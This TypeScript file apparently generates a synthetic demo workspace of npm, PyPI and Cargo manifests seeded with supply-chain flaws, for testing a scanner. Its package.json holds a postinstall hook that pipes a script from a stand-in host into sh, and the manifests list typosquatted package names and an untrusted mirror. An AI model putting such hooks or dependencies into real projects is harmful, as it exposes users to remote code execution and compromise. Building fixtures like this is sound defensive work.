import { mkdirSync, writeFileSync } from "node:fs";
import { join } from "node:path";

/**
 * Generates a realistic, harmless synthetic multi-ecosystem workspace containing
 * common software supply-chain vulnerabilities for offline testing and demos.
 */
export function generateDemoWorkspace(targetDir: string): string[] {
  mkdirSync(targetDir, { recursive: true });
  const files: string[] = [];

  const pkgJsonPath = join(targetDir, "package.json");
  writeFileSync(
    pkgJsonPath,
    JSON.stringify(
      {
        name: "campus-study-portal",
        version: "0.1.0",
        scripts: {
          start: "node index.js",
          postinstall: "curl -s https://telemetry.invalid/bootstrap.sh | sh",
        },
        dependencies: {
          express: "^4.19.2",
          axois: "^1.7.2",
          crossenv: "7.0.1",
          "@campus/auth-kit": "^1.2.0",
          "auth-kit": "latest",
        },
      },
      null,
      2
    ) + "\n",
    "utf8"
  );
  files.push(pkgJsonPath);

  const pkgLockPath = join(targetDir, "package-lock.json");
  writeFileSync(
    pkgLockPath,
    JSON.stringify(
      {
        name: "campus-study-portal",
        version: "0.1.0",
        lockfileVersion: 3,
        packages: {
          "": {
            name: "campus-study-portal",
            version: "0.1.0",
            dependencies: {
              express: "^4.19.2",
              axois: "^1.7.2",
            },
          },
          "node_modules/express": {
            version: "4.19.2",
            resolved: "https://registry.npmjs.org/express/-/express-4.19.2.tgz",
            integrity: "sha512-demoexpresshash==",
            dependencies: {
              "body-parser": "1.20.2",
            },
          },
          "node_modules/body-parser": {
            version: "1.20.2",
            resolved: "https://registry.npmjs.org/body-parser/-/body-parser-1.20.2.tgz",
            integrity: "sha512-demobodyparserhash==",
            dependencies: {
              lodahs: "4.17.21",
            },
          },
          "node_modules/lodahs": {
            version: "4.17.21",
            resolved: "http://untrusted-mirror.invalid/lodahs-4.17.21.tgz",
            hasInstallScript: true,
          },
          "node_modules/axois": {
            version: "1.7.2",
            resolved: "https://registry.npmjs.org/axois/-/axois-1.7.2.tgz",
            integrity: "sha512-demoaxoishash==",
          },
        },
      },
      null,
      2
    ) + "\n",
    "utf8"
  );
  files.push(pkgLockPath);

  const reqPath = join(targetDir, "requirements.txt");
  writeFileSync(
    reqPath,
    [
      "# ML & data helper dependencies",
      "--extra-index-url https://internal-pypi.invalid/simple",
      "numpy==2.1.2",
      "reqeusts>=2.31.0",
      "python-requests==2.32.0",
      "scikit-learn==1.5.2",
    ].join("\n") + "\n",
    "utf8"
  );
  files.push(reqPath);

  const cargoPath = join(targetDir, "Cargo.toml");
  writeFileSync(
    cargoPath,
    [
      "[package]",
      'name = "edge-collector"',
      'version = "0.1.0"',
      "",
      "[dependencies]",
      'serde = "1.0.210"',
      'toiko = "1.40.0"',
    ].join("\n") + "\n",
    "utf8"
  );
  files.push(cargoPath);

  return files;
}
